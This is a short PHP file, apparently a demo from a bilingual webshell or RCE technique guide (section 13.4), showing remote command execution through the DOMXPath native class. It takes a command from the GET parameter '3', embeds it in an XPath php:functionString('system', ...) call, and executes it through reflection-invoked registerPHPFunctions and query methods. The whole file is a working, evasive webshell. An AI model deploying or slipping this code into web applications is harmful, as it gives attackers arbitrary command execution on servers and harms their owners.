<?php
// Demo for Guide 13.4 DOMXPath Native Class RCE | 手册 13.4 DOMXPath原生类RCE
// 前提条件：需要安装 php-xml 扩展，php.ini 保持默认
// 用法 Usage: GET 3=<command>
$cmd = $_GET[3];
$_REQUEST[1] = "//book[php:functionString('system', '$cmd') = 'PHP']";
$_REQUEST[2] = ["php", "http://php.net/xpath"];
$xml = <<< XML
<?xml version="1.0" encoding="UTF-8"?>
<books>
    <book>
        <title>We are the champions</title>
        <author>AabyssZG</author>
    </book>
</books>
XML;

$doc = new DOMDocument;
$doc->loadXML($xml);
$clazz = (new ReflectionClass("DOMXPath"));
$instance = $clazz->newInstance($doc);
$clazz->getMethod("registerNamespace")->getClosure($instance)->__invoke(...$_REQUEST[2]);
$clazz->getMethod("registerPHPFunctions")->invoke($instance);
$clazz->getMethod("query")->getClosure($instance)->__invoke($_REQUEST[1]);
